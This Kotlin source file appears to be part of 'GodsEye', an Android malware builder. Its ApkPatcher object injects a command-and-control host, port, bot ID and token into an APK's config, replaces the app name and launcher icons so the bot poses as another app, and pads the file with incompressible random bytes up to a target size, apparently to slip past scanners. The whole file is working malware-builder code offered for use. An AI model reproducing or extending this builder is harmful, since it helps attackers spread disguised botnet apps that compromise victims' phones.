package com.godseye.generator

import java.io.File
import java.io.FileOutputStream
import java.util.zip.CRC32
import java.util.zip.ZipEntry
import java.util.zip.ZipInputStream
import java.util.zip.ZipOutputStream

data class PatchSpec(
    val c2Host: String, val c2Port: Int, val botId: String,
    val genId: String, val tokenHash: String, val appLabel: String,
    val pkgName: String, val scheme: String, val iconSet: Map<String, ByteArray>,
    // Size padding — target APK size in bytes (0 = no padding)
    val targetSizeBytes: Long = 0L
)

object ApkPatcher {

    private const val ALIGN = 4096

    fun patch(baseApk: ByteArray, spec: PatchSpec, workDir: File): ByteArray {
        val cfg = """
            {"c2_host":"${spec.c2Host}","c2_port":${spec.c2Port},
             "bot_id":"${spec.botId}","gen_id":"${spec.genId}",
             "token_hash":"${spec.tokenHash}","scheme":"${spec.scheme}",
             "path":"/ws"}
        """.trimIndent().toByteArray()

        val out = File(workDir, "patched.apk").apply { delete() }
        val iconBuckets = spec.iconSet

        ZipInputStream(baseApk.inputStream()).use { zin ->
            ZipOutputStream(FileOutputStream(out)).use { zout ->
                var e = zin.nextEntry
                while (e != null) {
                    val name = e.name
                    var data = zin.readBytes()

                    when {
                        name == "assets/config.json" -> data = cfg
                        name == "res/values/strings.xml" && spec.appLabel.isNotBlank() -> {
                            val txt = String(data, Charsets.UTF_8)
                            val re = Regex("""(<string name="app_name">)[^<]*(</string>)""")
                            data = re.replace(txt) {
                                "${it.groupValues[1]}${spec.appLabel}${it.groupValues[2]}"
                            }.toByteArray(Charsets.UTF_8)
                        }
                        name.endsWith(".png") -> {
                            val bucket = iconBuckets.keys.firstOrNull {
                                name.startsWith("$it/") && name.substringAfterLast('/').startsWith("ic_launcher")
                            }
                            if (bucket != null) data = iconBuckets[bucket]!!
                        }
                    }

                    val isStored = name == "resources.arsc"
                    val isSo    = name.endsWith(".so")

                    val entry = ZipEntry(name)
                    if (isStored || isSo) {
                        entry.method = ZipEntry.STORED
                        entry.size   = data.size.toLong()
                        entry.crc    = crc32(data)
                    } else {
                        entry.method = ZipEntry.DEFLATED
                    }

                    if (entry.method == ZipEntry.STORED) {
                        val pad = alignmentPad(name)
                        if (pad > 0) entry.extra = ByteArray(pad) { 0 }
                    }

                    zout.putNextEntry(entry)
                    zout.write(data)
                    zout.closeEntry()
                    e = zin.nextEntry
                }

                // ── Size padding — valid STORED ZIP entry, never raw append ──
                if (spec.targetSizeBytes > 0) {
                    val current = out.length() // approximate current size
                    val needed  = spec.targetSizeBytes - current - 1024 // reserve 1KB for EOCD
                    if (needed > 0) {
                        val padEntry = ZipEntry("assets/pad.bin")
                        padEntry.method = ZipEntry.STORED

                        // Generate pseudo-random incompressible bytes in chunks
                        val chunkSize = 65536
                        val chunks    = (needed / chunkSize).toInt()
                        val remainder = (needed % chunkSize).toInt()
                        val totalPad  = (chunks.toLong() * chunkSize + remainder)
                            .coerceAtMost(499L * 1024L * 1024L).toInt()

                        val padBytes  = generatePad(totalPad.toLong())
                        padEntry.size = padBytes.size.toLong()
                        padEntry.crc  = crc32(padBytes)

                        zout.putNextEntry(padEntry)
                        zout.write(padBytes)
                        zout.closeEntry()
                    }
                }
            }
        }

        return out.readBytes()
    }

    private fun generatePad(size: Long): ByteArray {
        val buf   = ByteArray(size.coerceAtMost(499L * 1024 * 1024).toInt())
        var state = System.nanoTime() or 1L
        var i     = 0
        while (i < buf.size) {
            state  = state xor (state shl 13)
            state  = state xor (state ushr 7)
            state  = state xor (state shl 17)
            val chunk = minOf(8, buf.size - i)
            for (b in 0 until chunk) {
                buf[i++] = ((state ushr (b * 8)) and 0xFF).toByte()
            }
        }
        return buf
    }

    private fun crc32(b: ByteArray): Long {
        val c = CRC32(); c.update(b); return c.value
    }

    private fun alignmentPad(name: String): Int {
        val headerGuess = 30 + name.toByteArray(Charsets.UTF_8).size
        val needed = (ALIGN - (headerGuess % ALIGN)) % ALIGN
        return if (needed == 0) 0 else needed
    }
}
